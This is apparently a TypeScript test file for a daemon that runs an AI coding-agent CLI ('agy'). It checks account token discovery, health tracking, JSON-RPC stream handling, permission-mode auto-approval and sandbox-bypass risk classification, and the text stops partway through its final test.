import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { pathToFileURL } from "node:url";
import { removeTempDirAsync, writeFakeNodeBin, writeFakeNodeWrapper } from "../testUtils.ts";

import { AcpJsonRpcError, AgyAcpProcess, sanitizeAcpStderrExcerpt } from "./AgyAcpProcess.ts";
import {
  AgyAccountHealthStore,
  isAccountDisabledError,
  isQuotaBlockedError,
  isStandaloneDisabledReplyText,
} from "./accountHealth.ts";
import { findAgyAccount, listAgyAccounts } from "./accounts.ts";
import { readLatestAgyCompactionInfo } from "./telemetryReader.ts";
import {
  buildAgyClientInfo,
  buildAgyPromptPayload,
  buildAgySystemPromptAppend,
  buildElicitationAcceptContent,
  buildUnifiedAgyModes,
  classifyAgyPermissionRisk,
  DEFAULT_ACP_PROMPT_CAPABILITIES,
  DEFAULT_AGY_SLASH_COMMANDS,
  AgySessionManager,
  describeToolContent,
  extractAgyStepsTodos,
  extractAgyTaskMetadata,
  extractBypassSandbox,
  getFallbackAgyModes,
  isAgySandboxAvailable,
  localizeAgyAutoReviewTrigger,
  normalizeAgyAvailableCommands,
  localizeAgyMode,
  localizeAgyModes,
  mergeAcpUsageRecords,
  MAX_AGY_INLINE_MEDIA_ITEM_BYTES,
  MAX_AGY_INLINE_MEDIA_TOTAL_BYTES,
  normalizeAgyCliModels,
  parseAcpAutoReview,
  parseAcpPromptCapabilities,
  parseElicitationRequest,
  resolveAgyAttachmentMimeType,
  shouldAutoApproveAgyPermission,
} from "./AgySessionManager.ts";
import type { DaemonConfig } from "../config.ts";
import { KeyCodeDatabase } from "../db.ts";
import type { DaemonEventBus } from "../pi/runtime.ts";
import { buildContextSeed } from "../engines.ts";
import { buildBuiltinChannels, getDriverCapabilities } from "../channels/ChannelRegistry.ts";

function makeAccountsDir(): { dir: string; cleanup: () => void } {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "keycode-agy-"));
  return { dir, cleanup: () => fs.rmSync(dir, { recursive: true, force: true }) };
}

function writeToken(home: string, email: string): void {
  const tokenDir = path.join(home, ".gemini", "antigravity-cli");
  fs.mkdirSync(tokenDir, { recursive: true });
  fs.writeFileSync(
    path.join(tokenDir, "antigravity-oauth-token"),
    JSON.stringify({ token: "t", auth_method: "consumer", id_token_email: email }),
  );
}

test("listAgyAccounts 只认带 oauth token 的影子 HOME", () => {
  const { dir, cleanup } = makeAccountsDir();
  try {
    writeToken(path.join(dir, "acct-b"), "b@example.com");
    writeToken(path.join(dir, "acct-a"), "a@example.com");
    fs.mkdirSync(path.join(dir, "half-baked"), { recursive: true });

    const accounts = listAgyAccounts(dir);
    assert.deepEqual(
      accounts.map((account) => account.email),
      ["a@example.com", "b@example.com"],
    );
    assert.equal(accounts[0]?.id, "acct-a");
    assert.ok(accounts[0]?.tokenUpdatedAt);
  } finally {
    cleanup();
  }
});

test("listAgyAccounts 对不存在的目录返回空数组而不是抛错", () => {
  assert.deepEqual(listAgyAccounts(path.join(os.tmpdir(), "keycode-missing-agy-dir")), []);
});

test("findAgyAccount 按目录名查账号，找不到返回 null", () => {
  const { dir, cleanup } = makeAccountsDir();
  try {
    writeToken(path.join(dir, "acct-a"), "a@example.com");
    assert.equal(findAgyAccount(dir, "acct-a")?.email, "a@example.com");
    assert.equal(findAgyAccount(dir, "nope"), null);
    assert.equal(findAgyAccount(dir, null), null);
  } finally {
    cleanup();
  }
});

test("健康状态落盘后能读回，坏文件退化为空表", () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "keycode-health-"));
  try {
    const store = new AgyAccountHealthStore(dir);
    assert.equal(store.get("acct").status, "unknown");

    store.mark("acct", "disabled", "disabled in this account");
    assert.equal(store.get("acct").status, "disabled");
    assert.match(store.get("acct").error ?? "", /disabled/);

    // 重新加载（模拟进程重启）
    const reloaded = new AgyAccountHealthStore(dir);
    assert.equal(reloaded.get("acct").status, "disabled");

    // 非法内容要被丢弃，而不是把脏数据当状态用
    fs.writeFileSync(path.join(dir, "agy-account-health.json"), JSON.stringify({ acct: { status: "wat" } }));
    const dirty = new AgyAccountHealthStore(dir);
    assert.equal(dirty.get("acct").status, "unknown");
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("只有 Google 的封号文案才算账号被停用", () => {
  assert.equal(
    isAccountDisabledError(
      "PERMISSION_DENIED (code 403): This service has been disabled in this account for violation of Terms of Service.",
    ),
    true,
  );
  assert.equal(isAccountDisabledError("agy acp 请求超时: session/prompt"), false);
  assert.equal(isAccountDisabledError("connect ECONNREFUSED 127.0.0.1:443"), false);
});

test("describeToolContent 处理文本与 diff 两种形状", () => {
  const text = describeToolContent([{ type: "text", text: "hello" }]);
  assert.equal(text, "hello");

  const diff = describeToolContent([
    {
      type: "diff",
      path: "/tmp/a.txt",
      oldText: "old",
      newText: "new",
    },
  ]);
  assert.match(diff, /编辑文件: \/tmp\/a\.txt/);
  assert.match(diff, /- old/);
  assert.match(diff, /\+ new/);

  // 空内容 / omitted patch 不应炸
  assert.equal(describeToolContent([]), "");
  assert.equal(describeToolContent(undefined), "");
  assert.match(describeToolContent([{ type: "diff", path: "/tmp/a.txt", patch: { format: "omitted" } }]), /编辑文件/);
});

test("buildContextSeed 压缩历史并保留尾部", () => {
  const messages = [
    { role: "user", text: "第一条" },
    { role: "assistant", text: "" },
    { role: "assistant", text: "第二条" },
  ] as never[];
  const seed = buildContextSeed(messages);
  assert.ok(seed);
  assert.match(seed ?? "", /用户：第一条/);
  assert.match(seed ?? "", /助手：第二条/);
  // 空消息不参与
  assert.equal((seed ?? "").match(/助手：/g)?.length, 1);

  assert.equal(buildContextSeed([]), null);
  assert.equal(buildContextSeed([{ role: "user", text: "   " }] as never[]), null);
});

function makeTestManager(overrides?: { readonly agyBin?: string }): {
  manager: AgySessionManager;
  db: KeyCodeDatabase;
  dir: string;
  events: Array<{ scope: "all" | "thread"; threadId?: string; event: { type: string; payload: unknown } }>;
  cleanup: () => void;
} {
  const { dir, cleanup } = makeAccountsDir();
  const config: DaemonConfig = {
    dataDir: dir,
    dbPath: ":memory:",
    sessionsDir: path.join(dir, "sessions"),
    worktreesDir: path.join(dir, "worktrees"),
    uploadsDir: path.join(dir, "uploads"),
    host: "127.0.0.1",
    port: 3888,
    piBin: process.execPath,
    agyBin: overrides?.agyBin ?? "/nonexistent/agy-bin-for-test",
    agyAccountsDir: path.join(dir, "accounts"),
    agyDisabledAccountsDir: path.join(dir, "accounts-disabled"),
    agyDefaultAccount: "",
    agyAutoApprove: false,
    turnStallMs: 120_000,
  };
  const events: Array<{ scope: "all" | "thread"; threadId?: string; event: { type: string; payload: unknown } }> = [];
  const bus: DaemonEventBus = {
    broadcastAll(event) {
      events.push({ scope: "all", event });
    },
    broadcastThread(threadId, event) {
      events.push({ scope: "thread", threadId, event });
    },
  };
  const db = new KeyCodeDatabase(":memory:");
  const manager = new AgySessionManager(config, db, bus);
  return {
    manager,
    db,
    dir,
    events,
    cleanup: () => {
      manager.shutdown();
      cleanup();
    },
  };
}

test("agy 收到任意 session/update 都刷新活性时间并节流合并流式分片", async () => {
  const { manager, events, cleanup } = makeTestManager();
  type FakeSession = {
    threadId: string;
    lastActivityAt: number;
    streamFlushTimer: NodeJS.Timeout | null;
    activeTurn: {
      messageId: string;
      text: string;
      thinking: string;
      toolCalls: Map<string, unknown>;
    };
  };
  const internals = manager as unknown as {
    sessions: Map<string, FakeSession>;
    onNotification(session: FakeSession, method: string, params: unknown): void;
  };

  try {
    const silenceMs = 11 * 60_000;
    const session: FakeSession = {
      threadId: "t-stream",
      lastActivityAt: Date.now() - silenceMs,
      streamFlushTimer: null,
      activeTurn: { messageId: "m1", text: "", thinking: "", toolCalls: new Map() },
    };
    internals.sessions.set(session.threadId, session);

    internals.onNotification(session, "session/update", {
      update: { sessionUpdate: "agent_message_chunk", content: { type: "text", text: "编译" } },
    });
    internals.onNotification(session, "session/update", {
      update: { sessionUpdate: "agent_message_chunk", content: { type: "text", text: "中" } },
    });

    // 心跳之后重新变「新鲜」，且两次分片在 50ms 窗口内只调度一次 flush
    assert.ok(Date.now() - session.lastActivityAt < 60_000);
    assert.equal(session.activeTurn.text, "编译中");
    assert.equal(events.filter((e) => e.event.type === "stream.delta").length, 0);

    await new Promise((r) => setTimeout(r, 70));
    const deltas = events.filter((e) => e.event.type === "stream.delta");
    assert.equal(deltas.length, 1);
    assert.equal((deltas[0]?.event.payload as { liveStream?: { text?: string } }).liveStream?.text, "编译中");
  } finally {
    internals.sessions.clear();
    cleanup();
  }
});

test("reapIdle 不误杀仍有 running 工具的静默长回合，但会收尾无工具卡死的回合", () => {
  const { manager, db, cleanup } = makeTestManager();
  const runningThread = db.createThread({
    projectId: null,
    title: "跑测试中",
    cwd: "/tmp/keycode",
    engine: "agy",
  });
  const stalledThread = db.createThread({
    projectId: null,
    title: "provider卡死",
    cwd: "/tmp/keycode",
    engine: "agy",
  });
  db.updateThread(runningThread.id, { status: "running" });
  db.updateThread(stalledThread.id, { status: "running" });

  const internals = manager as unknown as {
    sessions: Map<string, Record<string, unknown>>;
    reapIdle(): void;
  };
  const noopProc = {
    isClosed: false,
    notify() {},
    kill() {},
  };

  try {
    const oldTs = Date.now() - 17 * 60_000;
    internals.sessions.set(runningThread.id, {
      threadId: runningThread.id,
      channelId: "agy",
      proc: noopProc,
      sessionId: "s-run",
      cwd: "/tmp/keycode",
      accountId: null,
      modelId: null,
      lastActivityAt: oldTs,
      activeTurn: {
        messageId: "m-run",
        text: "正在执行 gradle...",
        thinking: "",
        toolCalls: new Map([
          [
            "tc-1",
            {
              toolCallId: "tc-1",
              toolName: "run_command",
              argsSummary: "./gradlew test",
              argsJson: "{}",
              status: "running",
              resultText: null,
              durationMs: null,
            },
          ],
        ]),
        toolStartedAt: new Map(),
        startedAt: oldTs,
        usage: null,
        contextUsed: 0,
        contextWindow: 1_048_576,
      },
      models: [],
      configOptions: [],
      availableModes: [],
      currentModeId: null,
      sandboxAvailableAtStart: isAgySandboxAvailable(),
      permission: "follow",
      settledExternally: false,
      streamFlushTimer: null,
      queue: [],
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
    });

    internals.sessions.set(stalledThread.id, {
      threadId: stalledThread.id,
      channelId: "agy",
      proc: noopProc,
      sessionId: "s-stall",
      cwd: "/tmp/keycode",
      accountId: null,
      modelId: null,
      lastActivityAt: oldTs,
      activeTurn: {
        messageId: "m-stall",
        text: "",
        thinking: "",
        toolCalls: new Map(),
        toolStartedAt: new Map(),
        startedAt: oldTs,
        usage: null,
        contextUsed: 0,
        contextWindow: 1_048_576,
      },
      models: [],
      configOptions: [],
      availableModes: [],
      currentModeId: null,
      sandboxAvailableAtStart: isAgySandboxAvailable(),
      permission: "follow",
      settledExternally: false,
      streamFlushTimer: null,
      queue: [],
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
    });

    internals.reapIdle();

    // 跑着长工具的回合必须保留
    assert.equal(db.getThreadSummary(runningThread.id)?.status, "running");
    assert.ok(internals.sessions.get(runningThread.id)?.activeTurn);
    // 没有任何运行中工具且静默超 10 分钟的回合被收尾，并从 sessions 中摘除回收卡死进程
    assert.equal(db.getThreadSummary(stalledThread.id)?.status, "error");
    assert.equal(internals.sessions.get(stalledThread.id), undefined);
  } finally {
    cleanup();
  }
});

test("abortThread 后旧 session/prompt 迟到回包不会覆盖状态或伤及新回合", async () => {
  const { manager, db, cleanup } = makeTestManager();
  const thread = db.createThread({
    projectId: null,
    title: "中断竞态",
    cwd: "/tmp/keycode",
    engine: "agy",
  });

  let resolveFirst!: (value: unknown) => void;
  let resolveSecond!: (value: unknown) => void;
  let callIndex = 0;

  const fakeProc = {
    isClosed: false,
    notify() {},
    kill() {},
    request() {
      callIndex += 1;
      if (callIndex === 1) {
        return new Promise((resolve) => {
          resolveFirst = resolve;
        });
      }
      return new Promise((resolve) => {
        resolveSecond = resolve;
      });
    },
  };

  const internals = manager as unknown as {
    sessions: Map<string, Record<string, unknown>>;
    startTurn(session: Record<string, unknown>, input: { text: string; images: [] }): void;
  };

  try {
    const session: Record<string, unknown> = {
      threadId: thread.id,
      channelId: "agy",
      proc: fakeProc,
      sessionId: "s-abort",
      cwd: "/tmp/keycode",
      accountId: null,
      modelId: null,
      lastActivityAt: Date.now(),
      activeTurn: null,
      models: [],
      configOptions: [],
      availableModes: [],
      currentModeId: null,
      sandboxAvailableAtStart: isAgySandboxAvailable(),
      permission: "follow",
      settledExternally: false,
      streamFlushTimer: null,
      queue: [],
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
    };
    internals.sessions.set(thread.id, session);

    // 发起第一轮，立即中断
    internals.startTurn(session, { text: "第一轮", images: [] });
    await manager.abortThread(thread.id);
    assert.equal(db.getThreadSummary(thread.id)?.status, "interrupted");

    // 紧接着发起第二轮，此时第一轮的 RPC 才迟到返回
    internals.startTurn(session, { text: "第二轮", images: [] });
    const secondTurn = session.activeTurn;
    resolveFirst({ stopReason: "end_turn" });
    await Promise.resolve();
    await Promise.resolve();

    // 第二轮必须安然无恙
    assert.equal(session.activeTurn, secondTurn);
    assert.equal(db.getThreadSummary(thread.id)?.status, "running");

    // 第二轮正常完成
    resolveSecond({ stopReason: "end_turn" });
    await Promise.resolve();
    await Promise.resolve();
    assert.equal(session.activeTurn, null);
    assert.equal(db.getThreadSummary(thread.id)?.status, "idle");
  } finally {
    cleanup();
  }
});

test("AgyAcpProcess 单块多行 JSON-RPC 分帧无遗漏", async () => {
  const notifications: Array<{ method: string; params: unknown }> = [];
  const proc = new AgyAcpProcess({
    bin: process.execPath,
    cwd: process.cwd(),
    extraArgs: [],
    onNotification: (method, params) => notifications.push({ method, params }),
  });
  try {
    // 绕过外部二进制：直接通过内部 onData 验证多行粘包/半包处理
    const internals = proc as unknown as { onData(chunk: string): void };
    internals.onData(
      `${JSON.stringify({ jsonrpc: "2.0", method: "session/update", params: { n: 1 } })}\n` +
        `${JSON.stringify({ jsonrpc: "2.0", method: "session/update", params: { n: 2 } })}\n` +
        `{"jsonrpc":"2.0","method":"session/update",`,
    );
    assert.equal(notifications.length, 2);
    internals.onData(`"params":{"n":3}}\n`);
    assert.equal(notifications.length, 3);
    assert.deepEqual(notifications.map((n) => (n.params as { n: number }).n), [1, 2, 3]);
  } finally {
    proc.kill();
  }
});


test("normalizeAgyCliModels 归并档位后缀并保留真实模型名中的 medium", () => {
  const normalized = normalizeAgyCliModels([
    { modelId: "gemini-3.8-flash-high", name: "Gemini 3.8 Flash (High)" },
    { modelId: "gemini-3.8-flash-medium", name: "Gemini 3.8 Flash (Medium)" },
    { modelId: "gemini-3.8-flash-low", name: "Gemini 3.8 Flash (Low)" },
    { modelId: "gemini-4-neon-xhigh", name: "Gemini 4 Neon (Extra)" },
    { modelId: "gemini-4-neon-low", name: "Gemini 4 Neon (Low)" },
    { modelId: "claude-sonnet-5-xhigh", name: "Claude Sonnet 5 (Extra)" },
    { modelId: "claude-opus-5-5", name: "Claude Opus 5.5" },
    { modelId: "gpt-oss-120b-medium", name: "GPT OSS 120B" },
  ]);

  assert.deepEqual(
    normalized.models.map((model) => model.modelId),
    [
      "gemini-3.8-flash",
      "gemini-4-neon",
      "claude-sonnet-5",
      "claude-opus-5-5",
      "gpt-oss-120b-medium",
    ],
  );
  assert.equal(normalized.models[0]?.name, "Gemini 3.8 Flash");
  assert.equal(normalized.models[2]?.name, "Claude Sonnet 5");
  assert.deepEqual(normalized.thinkingLevelsByModel.get("gemini-3.8-flash"), ["low", "medium", "high"]);
  assert.deepEqual(normalized.thinkingLevelsByModel.get("gemini-4-neon"), ["low", "xhigh"]);
  assert.deepEqual(normalized.thinkingLevelsByModel.get("claude-sonnet-5"), ["xhigh"]);
  assert.deepEqual(normalized.thinkingLevelsByModel.get("gpt-oss-120b-medium"), []);
});

test("沙盒开关决定 auto 模式兜底是否可用", () => {
  const restricted = isAgySandboxAvailable({
    readFileSync: (filePath) => (filePath.includes("apparmor_restrict") ? "1\n" : "1\n"),
  });
  assert.equal(restricted, false);
  assert.equal(getFallbackAgyModes(false).some((mode) => mode.id === "auto"), false);

  const available = isAgySandboxAvailable({
    readFileSync: (filePath) => {
      if (filePath.includes("apparmor_restrict")) return "0\n";
      throw new Error("sysctl 不存在");
    },
  });
  assert.equal(available, true);
  assert.equal(getFallbackAgyModes(true).some((mode) => mode.id === "auto"), true);
});

test("BypassSandbox 参数被识别为沙盒突破", () => {
  // agy 用它表达"这条命令到宿主机跑"，必须能被审计链识别。
  assert.equal(extractBypassSandbox({ BypassSandbox: true, CommandLine: "ssh host" }), true);
  assert.equal(extractBypassSandbox({ bypass_sandbox: true }), true);
  assert.equal(extractBypassSandbox({ BypassSandbox: "true" }), true);
  // 普通工具调用不能被误判成突破，否则界面会满屏红标。
  assert.equal(extractBypassSandbox({ BypassSandbox: false, CommandLine: "ls" }), false);
  assert.equal(extractBypassSandbox({ CommandLine: "ls" }), false);
  assert.equal(extractBypassSandbox(null), false);
  assert.equal(extractBypassSandbox("BypassSandbox: true"), false);
});

test("agy 模式名与描述统一汉化，过滤 plan、支持托管模式并保留未知 id 原文", () => {
  // agy 自己返回的是英文（Auto / Accept edits / Auto edit / YOLO），对外暴露前必须汉化并过滤 plan。
  const localized = localizeAgyModes([
    { id: "default", name: "Default", description: "Ask before acting" },
    { id: "accept-edits", name: "Accept edits" },
    { id: "auto_edit", name: "Auto edit" },
    { id: "auto", name: "Auto", description: "Auto-approve everything" },
    { id: "yolo", name: "YOLO" },
    { id: "plan", name: "Plan" },
    { id: "fast", name: "Fast" },
    { id: "brand-new-mode", name: "Brand new", description: "Keep me" },
  ]);
  assert.deepEqual(
    localized.map((mode) => [mode.id, mode.name]),
    [
      ["default", "监督询问"],
      ["accept-edits", "自动接受编辑"],
      ["auto_edit", "自动接受编辑"],
      ["auto", "自动"],
      ["yolo", "全放行"],
      ["fast", "快速"],
      ["brand-new-mode", "Brand new"],
    ],
  );
  assert.equal(localized[0]?.description, "执行命令与编辑文件前先询问确认");
  assert.equal(localized[6]?.description, "Keep me");

  // 统一 4 档列表在 CLI 未暴露 yolo 时自动补齐「全放行」且剔除 plan。
  const unifiedFromCli = buildUnifiedAgyModes([
    { id: "default", name: "Default" },
    { id: "accept-edits", name: "Accept edits" },
    { id: "auto", name: "Auto" },
    { id: "plan", name: "Plan" },
  ]);
  assert.deepEqual(
    unifiedFromCli.map((mode) => [mode.id, mode.name]),
    [
      ["default", "监督询问"],
      ["accept-edits", "自动接受编辑"],
      ["auto", "自动"],
      ["yolo", "全放行"],
    ],
  );

  // 兜底列表同样汉化、不含 plan 且始终携带全放行。
  const fallbackCli = getFallbackAgyModes(true, false);
  assert.deepEqual(
    fallbackCli.map((mode) => [mode.id, mode.name]),
    [
      ["default", "监督询问"],
      ["accept-edits", "自动接受编辑"],
      ["auto", "自动"],
      ["yolo", "全放行"],
    ],
  );
  const fallbackManaged = getFallbackAgyModes(false, true);
  assert.deepEqual(
    fallbackManaged.map((mode) => [mode.id, mode.name]),
    [
      ["default", "监督询问"],
      ["auto_edit", "自动接受编辑"],
      ["yolo", "全放行"],
    ],
  );
  assert.equal(fallbackCli.every((mode) => !/^[A-Za-z ]+$/.test(mode.name ?? "")), true);
  assert.equal(localizeAgyMode({ id: "yolo" }).name, "全放行");
});


test("agy systemPrompt 固定携带长命令等待规则并拼接历史摘要", () => {
  const base = buildAgySystemPromptAppend(null);
  assert.match(base, /WaitMsBeforeAsync=1800000/);
  assert.match(base, /RunPersistent=false/);
  assert.match(base, /daemon\/scripts\/test\.sh/);

  const seeded = buildAgySystemPromptAppend("  历史交接摘要  ");
  assert.ok(seeded.startsWith(base));
  assert.ok(seeded.endsWith("历史交接摘要"));
});


test("prompt 返回后仍等待 running 工具终结才完成回合", async () => {
  const { manager, db, cleanup } = makeTestManager();
  const thread = db.createThread({
    projectId: null,
    title: "后台长命令",
    cwd: "/tmp/keycode",
    engine: "agy",
  });
  let resolvePrompt!: (value: { stopReason: string }) => void;
  const fakeProc = {
    isClosed: false,
    notify() {},
    kill() {},
    request() {
      return new Promise<{ stopReason: string }>((resolve) => {
        resolvePrompt = resolve;
      });
    },
  };
  const internals = manager as unknown as {
    sessions: Map<string, Record<string, unknown>>;
    startTurn(session: Record<string, unknown>, input: { text: string; images: [] }): void;
    onNotification(session: Record<string, unknown>, method: string, params: unknown): void;
  };
  const session: Record<string, unknown> = {
    threadId: thread.id,
    channelId: "agy",
    proc: fakeProc,
    sessionId: "s-background",
    cwd: "/tmp/keycode",
    accountId: null,
    modelId: null,
    lastActivityAt: Date.now(),
    activeTurn: null,
    models: [],
    configOptions: [],
    availableModes: [],
    currentModeId: "auto",
    permission: "follow",
    settledExternally: false,
    streamFlushTimer: null,
    queue: [],
    pendingPermissions: new Map(),
    pendingElicitations: new Map(),
  };

  try {
    internals.sessions.set(thread.id, session);
    internals.startTurn(session, { text: "跑完整测试", images: [] });
    internals.onNotification(session, "session/update", {
      update: {
        sessionUpdate: "tool_call",
        toolCallId: "gradle-1",
        name: "run_command",
        status: "running",
        rawInput: { CommandLine: "./gradlew test" },
      },
    });

    resolvePrompt({ stopReason: "end_turn" });
    await Promise.resolve();
    await Promise.resolve();
    assert.ok(session.activeTurn, "后台工具仍在跑时回合必须保持打开");
    assert.equal(db.getThreadSummary(thread.id)?.status, "running");

    internals.onNotification(session, "session/update", {
      update: {
        sessionUpdate: "tool_call_update",
        toolCallId: "gradle-1",
        status: "completed",
        rawOutput: { output: "BUILD SUCCESSFUL" },
      },
    });
    assert.equal(session.activeTurn, null);
    assert.equal(db.getThreadSummary(thread.id)?.status, "idle");
    const last = db.listMessagesTail(thread.id, 1)[0];
    assert.equal(last?.toolCalls[0]?.status, "completed");
    assert.match(last?.toolCalls[0]?.resultText ?? "", /BUILD SUCCESSFUL/);
  } finally {
    cleanup();
  }
});


test("提取子代理与后台任务元数据，普通 run_command 不误判为后台任务", () => {
  assert.deepEqual(
    extractAgyTaskMetadata({
      toolCallId: "sub-1",
      name: "invoke_subagent",
      rawInput: { TypeName: "research", Prompt: "检查测试" },
      rawOutput: { output: "agent-42 已启动" },
      status: "running",
    }),
    {
      taskKind: "subagent",
      taskId: "agent-42",
      taskAction: "invoke",
      taskLabel: "research",
    },
  );

  assert.deepEqual(
    extractAgyTaskMetadata({
      toolCallId: "call-2",
      name: "manage_task",
      rawInput: { Action: "status", TaskId: "session/task-2" },
      status: "completed",
    }),
    {
      taskKind: "background",
      taskId: "session/task-2",
      taskAction: "status",
      taskLabel: "session/task-2",
    },
  );

  assert.deepEqual(
    extractAgyTaskMetadata({
      toolCallId: "call-3",
      name: "run_command",
      rawInput: { CommandLine: "./gradlew test" },
      rawOutput: { output: "已转入后台 task-9" },
      status: "running",
    }),
    {
      taskKind: "background",
      taskId: "task-9",
      taskAction: "run",
      taskLabel: "./gradlew test",
    },
  );

  assert.equal(
    extractAgyTaskMetadata({
      toolCallId: "call-4",
      name: "run_command",
      rawInput: { CommandLine: "ls" },
      rawOutput: { output: "ok" },
      status: "completed",
    }),
    null,
  );
});

test("提取新版 agy 多代理工具族元数据（Role/Workspace/conversationId/swarm/run_workflow）", () => {
  const cid = "9f149c1f-89e1-4d2d-bc97-689af66d6555";
  assert.deepEqual(
    extractAgyTaskMetadata({
      toolCallId: "sub-new",
      name: "invoke_subagent",
      rawInput: { TypeName: "research", Role: "Codebase Researcher", Workspace: "branch", Model: "flash" },
      rawOutput: { conversationId: cid },
      status: "completed",
    }),
    {
      taskKind: "subagent",
      taskId: cid,
      taskAction: "invoke",
      taskLabel: "Codebase Researcher · research [branch/flash]",
    },
  );

  assert.deepEqual(
    extractAgyTaskMetadata({
      toolCallId: "def-1",
      name: "define_subagent",
      rawInput: { Name: "security-auditor" },
      status: "completed",
    }),
    {
      taskKind: "subagent",
      taskId: null,
      taskAction: "define",
      taskLabel: "定义角色 · security-auditor",
    },
  );

  assert.deepEqual(
    extractAgyTaskMetadata({
      toolCallId: "msg-1",
      name: "send_message",
      rawInput: { Recipient: cid, Message: "继续查下一模块" },
      status: "completed",
    }),
    {
      taskKind: "subagent",
      taskId: cid,
      taskAction: "message",
      taskLabel: `联系子代理 · ${cid.slice(0, 8)}`,
    },
  );

  assert.deepEqual(
    extractAgyTaskMetadata({
      toolCallId: "mng-1",
      name: "manage_subagents",
      rawInput: { Action: "kill", ConversationIds: [cid] },
      status: "completed",
    }),
    {
      taskKind: "subagent",
      taskId: cid,
      taskAction: "kill",
      taskLabel: "管理子代理 · kill",
    },
  );

  assert.deepEqual(
    extractAgyTaskMetadata({
      toolCallId: "swm-1",
      name: "swarm",
      rawInput: { action: "add", name: "worker-ui" },
      rawOutput: { conversationId: cid },
      status: "completed",
    }),
    {
      taskKind: "swarm",
      taskId: cid,
      taskAction: "add",
      taskLabel: "蜂群 · add worker-ui",
    },
  );

  assert.deepEqual(
    extractAgyTaskMetadata({
      toolCallId: "swm-ch",
      name: "swarm",
      rawInput: { action: "channel", op: "create", channel: "ui" },
      status: "completed",
    }),
    {
      taskKind: "swarm",
      taskId: null,
      taskAction: "channel",
      taskLabel: "蜂群频道 · create #ui",
    },
  );

  assert.deepEqual(
    extractAgyTaskMetadata({
      toolCallId: "swm-post",
      name: "post_message",
      rawInput: { channel: "ui", text: "@coordinator [done]" },
      status: "completed",
    }),
    {
      taskKind: "swarm",
      taskId: null,
      taskAction: "post",
      taskLabel: "蜂群发帖 · #ui",
    },
  );

  assert.deepEqual(
    extractAgyTaskMetadata({
      toolCallId: "swm-read",
      name: "read_board",
      rawInput: { since: 5, channel: "ui" },
      status: "completed",
    }),
    {
      taskKind: "swarm",
      taskId: null,
      taskAction: "read",
      taskLabel: "蜂群 · 读板 #ui since #5",
    },
  );

  assert.deepEqual(
    extractAgyTaskMetadata({
      toolCallId: "swm-wait",
      name: "swarm_wait",
      rawInput: { since: 5, mentions_only: false },
      status: "completed",
    }),
    {
      taskKind: "swarm",
      taskId: null,
      taskAction: "wait",
      taskLabel: "蜂群 · 等待任意消息 (#5)",
    },
  );

  assert.deepEqual(
    extractAgyTaskMetadata({
      toolCallId: "wf-1",
      name: "run_workflow",
      rawInput: { Description: "并行审计 6 个模块" },
      status: "running",
    }),
    {
      taskKind: "subagent",
      taskId: null,
      taskAction: "workflow",
      taskLabel: "编排工作流 · 并行审计 6 个模块",
    },
  );
});

test("shouldAutoApproveAgyPermission 在原生 auto 模式下尊重 agy 升级的权限询问", () => {
  // 原生 auto 模式下 permission=follow 时，即便全局开启 agyAutoApprove 也不绕过 agy 主动升级的询问
  assert.equal(
    shouldAutoApproveAgyPermission({
      permission: "follow",
      globalAutoApprove: true,
      currentModeId: "auto",
      isQuestion: false,
      toolKind: "command",
    }),
    false,
  );
  // 显式 permission=auto 强制放行（非提问）
  assert.equal(
    shouldAutoApproveAgyPermission({
      permission: "auto",
      globalAutoApprove: false,
      currentModeId: "auto",
      isQuestion: false,
      toolKind: "command",
    }),
    true,
  );
  // 托管版 auto_edit / accept-edits 仅自动放行编辑，命令仍询问；yolo 自动放行（除非 permission=ask 或触发升级审查）
  assert.equal(
    shouldAutoApproveAgyPermission({
      permission: "follow",
      globalAutoApprove: false,
      currentModeId: "auto_edit",
      isQuestion: false,
      toolKind: "edit",
    }),
    true,
  );
  assert.equal(
    shouldAutoApproveAgyPermission({
      permission: "follow",
      globalAutoApprove: true,
      currentModeId: "accept-edits",
      isQuestion: false,
      toolKind: "command",
    }),
    false,
  );
  assert.equal(
    shouldAutoApproveAgyPermission({
      permission: "follow",
      globalAutoApprove: false,
      currentModeId: "yolo",
      isQuestion: false,
      toolKind: "command",
    }),
    true,
  );
  // 原生提问绝不自动放行
  assert.equal(
    shouldAutoApproveAgyPermission({
      permission: "auto",
      globalAutoApprove: true,
      currentModeId: "yolo",
      isQuestion: true,
      toolKind: "question",
    }),
    false,
  );
});

test("classifyAgyPermissionRisk 识别突破沙箱、高危命令与安全只读工具", () => {
  const bypass = classifyAgyPermissionRisk({
    toolCallId: "c1",
    name: "run_command",
    rawInput: { CommandLine: "docker ps", BypassSandbox: true },
  });
  assert.equal(bypass.riskLevel, "danger");
  assert.equal(bypass.bypassedSandbox, true);
  assert.equal(bypass.summary, "$ docker ps");

  const safe = classifyAgyPermissionRisk({
    toolCallId: "c2",
    name: "read_file",
    rawInput: { Path: "src/index.ts" },
  });
  assert.equal(safe.riskLevel, "safe");
  assert.equal(safe.bypassedSandbox, false);
});

test("extractAgyStepsTodos 正确映射 done/in_progress/pending/skipped/failed 并过滤非步骤参数", () => {
  assert.equal(extractAgyStepsTodos(null), null);
  assert.equal(extractAgyStepsTodos({ Path: "a.ts" }), null);
  assert.deepEqual(extractAgyStepsTodos({ steps: [] }), []);

  const todos = extractAgyStepsTodos({
    steps: [
      { title: "阅读源码", status: "done" },
      { title: "接入兼容", status: "in_progress" },
      { title: "可选跳过项", status: "skipped" },
      { title: "失败项", status: "failed" },
      { title: "运行验证", status: "pending" },
    ],
  });
  assert.deepEqual(todos, [
    { id: 1, subject: "阅读源码", description: "", activeForm: "阅读源码", status: "completed" },
    { id: 2, subject: "接入兼容", description: "", activeForm: "接入兼容", status: "in_progress" },
    { id: 3, subject: "可选跳过项", description: "", activeForm: "可选跳过项", status: "skipped" },
    { id: 4, subject: "失败项", description: "", activeForm: "失败项", status: "failed" },
    { id: 5, subject: "运行验证", description: "", activeForm: "运行验证", status: "pending" },
  ]);
});

test("agy update_steps 工具调用同步落库 Todo、广播 todos.updated 与 shell.snapshot 并美化工具摘要", () => {
  const { manager, db, events, cleanup } = makeTestManager();
  try {
    const thread = db.createThread({
      projectId: null,
      title: "steps test",
      cwd: "/tmp/keycode",
      engine: "agy",
    });

    const fakeManaged = {
      threadId: thread.id,
